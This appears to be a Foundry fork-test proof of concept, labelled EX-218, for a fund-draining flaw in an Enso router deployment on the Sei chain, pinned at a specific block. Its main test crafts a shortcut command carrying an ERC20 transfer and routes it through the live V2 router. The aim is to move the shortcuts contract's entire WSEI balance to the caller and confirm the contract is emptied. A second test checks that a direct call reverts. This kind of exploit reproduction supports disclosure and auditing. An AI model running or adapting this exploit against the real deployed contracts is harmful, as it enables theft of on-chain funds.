// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface IERC20 { function balanceOf(address) external view returns (uint256); }
struct Token { uint8 tokenType; bytes data; }
interface IEnsoRouterV2 { function routeSingle(Token calldata tokenIn, bytes calldata data) external payable returns (bytes memory); }
interface IEnsoRouterV1 { function routeSingle(address tokenIn, uint256 amountIn, bytes32[] calldata commands, bytes[] calldata state) external payable returns (bytes[] memory); }

/// @title EX-218 fresh-pin fork test (Sei primary, block 250636443)
/// @notice Run: forge test --match-path test/EX218LiveState.t.sol --fork-url $RPC_URL --fork-block-number 250636443 -vv
contract EX218LiveStateTest {
    address constant SEI_ROUTER   = 0x300b3D30aaBf46b05983284f0297D966E92bbeB2;
    address constant SEI_SHORTCUTS= 0xE532C864B7eD73B5188B8410AD2Acd4a7ed7BA26;
    address constant WSEI         = 0xE30feDd158A2e3b13e9badaeABaFc5516e95e8C7;

    function _cmd(address token) internal pure returns (bytes32 c) {
        bytes memory b = abi.encodePacked(bytes4(0xa9059cbb), bytes1(0x01), bytes1(0x00), bytes1(0x01), bytes1(0xff), bytes1(0xff), bytes1(0xff), bytes1(0xff), bytes1(0x00), token);
        require(b.length == 32, "cmd len");
        assembly { c := mload(add(b, 32)) }
    }

    function test_drainSeiWSEI_atFreshPin() public {
        uint256 amount = IERC20(WSEI).balanceOf(SEI_SHORTCUTS);
        require(amount == 9915753549928844757, "unexpected live balance");
        bytes32[] memory commands = new bytes32[](1);
        commands[0] = _cmd(WSEI);
        bytes[] memory state = new bytes[](2);
        state[0] = abi.encode(address(this));
        state[1] = abi.encode(amount);
        bytes memory inner = abi.encodeWithSelector(bytes4(0x95352c9f), bytes32(0), bytes32(0), commands, state);
        IEnsoRouterV2(SEI_ROUTER).routeSingle(Token({tokenType: 0, data: abi.encode(uint256(0))}), inner);
        require(IERC20(WSEI).balanceOf(address(this)) == amount, "recipient delta mismatch");
        require(IERC20(WSEI).balanceOf(SEI_SHORTCUTS) == 0, "shortcuts not emptied");
    }

    function test_negative_directExecuteShortcut_reverts() public {
        bytes32[] memory commands = new bytes32[](1);
        commands[0] = _cmd(WSEI);
        bytes[] memory state = new bytes[](2);
        state[0] = abi.encode(address(this));
        state[1] = abi.encode(uint256(1));
        // Direct call to shortcuts from non-router must revert NotPermitted()
        (bool ok,) = SEI_SHORTCUTS.call(abi.encodeWithSelector(bytes4(0x95352c9f), bytes32(0), bytes32(0), commands, state));
        require(!ok, "direct executeShortcut unexpectedly succeeded");
    }
}
